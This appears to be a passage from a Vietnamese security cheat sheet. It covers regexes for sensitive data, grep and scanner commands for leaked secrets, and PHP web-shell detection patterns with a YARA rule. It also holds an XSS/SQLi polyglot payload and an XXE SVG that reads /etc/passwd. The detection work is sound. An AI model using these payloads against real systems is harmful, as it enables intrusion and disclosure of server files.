Regex chỉ giúp khoanh vùng; chuỗi khớp chưa tự chứng minh đó là dữ liệu thật hoặc khóa còn dùng được.

```regex
# Mẫu số thẻ Visa.
4[0-9]{12}(?:[0-9]{3})?

# Mẫu số an sinh xã hội Hoa Kỳ.
(?!219-09-9999|078-05-1120)(?!666|000|9\d{2})\d{3}-(?!00)\d{2}-(?!0{4})\d{4}

# Mẫu email.
[a-zA-Z0-9._%+\-]+@[a-zA-Z0-9.\-]+\.[a-zA-Z]{2,}

# Mẫu địa chỉ IPv4.
\b(?:(?:25[0-5]|2[0-4][0-9]|[01]?[0-9][0-9]?)\.){3}(?:25[0-5]|2[0-4][0-9]|[01]?[0-9][0-9]?)\b
```

<a id="secret-scanning-commands"></a>

## Lệnh tìm secret

```bash
# Các mẫu khóa AWS.
grep -rE "AKIA[0-9A-Z]{16}" .

# Các mẫu private key.
grep -rE "-----BEGIN [A-Z ]*PRIVATE KEY-----" .

# Các chuỗi có khả năng là secret, cần phân loại thật/giả.
grep -rE "(?i)(password|secret|api_key|token|auth)\s*[=:]\s*['\"][^'\"]{8,}" .

# Các token JWT.
grep -rE "eyJ[a-zA-Z0-9_-]+\.eyJ[a-zA-Z0-9_-]+\.[a-zA-Z0-9_-]+" .

# Cách kiểm tự động.
trufflehog git https://github.com/target/repo --only-verified
gitleaks detect --source . --report-format json
```

<a id="web-shell-detection"></a>

# Nhận diện web shell

<a id="php-signatures"></a>

## Mẫu đáng nghi trong PHP

```regex
eval\s*\(\s*(base64_decode|str_rot13|gzinflate|gzuncompress)
\b(system|exec|passthru|shell_exec|proc_open|popen)\s*\(\s*\$_(GET|POST|REQUEST|COOKIE)
eval\s*\(\s*\$_(GET|POST|REQUEST|COOKIE)
assert\s*\(\s*\$_(GET|POST|REQUEST|COOKIE)
```

<a id="yara-rules"></a>

## Quy tắc YARA

```yara
rule PHP_Webshell_Generic {
    strings:
        $eval_get = /eval\s*\(\s*\$_(GET|POST|REQUEST|COOKIE)/
        $eval_b64 = /eval\s*\(\s*base64_decode\s*\(/
        $system_get = /system\s*\(\s*\$_(GET|POST|REQUEST|COOKIE)/
    condition:
        any of them
}
```

<a id="detection-commands"></a>

## Lệnh rà soát

```bash
grep -rn "eval(base64_decode" /var/www/html/
grep -rn "system(\$_" /var/www/html/
find /var/www/html -type f -name "*.php" -newer /tmp/ref -ls
grep "POST" /var/log/apache2/access.log | grep "\.php" | grep -v "wp-login\|wp-admin"
```

<a id="polyglots"></a>

## Polyglot — một chuỗi phù hợp với nhiều cách diễn giải

<a id="xsssqli"></a>

### XSS/SQLi

```
';alert(String.fromCharCode(88,83,83))//';alert(String.fromCharCode(88,83,83))//";alert(String.fromCharCode(88,83,83))//--></SCRIPT>">'><SCRIPT>alert(String.fromCharCode(88,83,83))</SCRIPT>
```

<a id="xxessrf-svg"></a>

### XXE/SSRF qua SVG

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<svg xmlns="http://www.w3.org/2000/svg"><image xlink:href="&xxe;"/></svg>
```

<a id="external-references"></a>

## Tài liệu tham khảo

- [SecLists](https://github.com/danielmiessler/SecLists): bộ danh sách từ cho nhiều mục đích kiểm thử.
- [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings): tra cứu payload; bản gốc ghi 65 nhóm.
- [HowToHunt](https://github.com/KathanP19/HowToHunt): hướng dẫn từng bước; bản gốc ghi 44 nhóm lỗi.
- [HackTricks](https://book.hacktricks.xyz/): tra cứu kỹ thuật bảo mật.
- [DefaultCreds](https://github.com/ihebski/DefaultCreds-cheat-sheet): thông tin xác thực mặc định.
- [xsinator.com](https://xsinator.com): công cụ kiểm tra XS-Leaks.
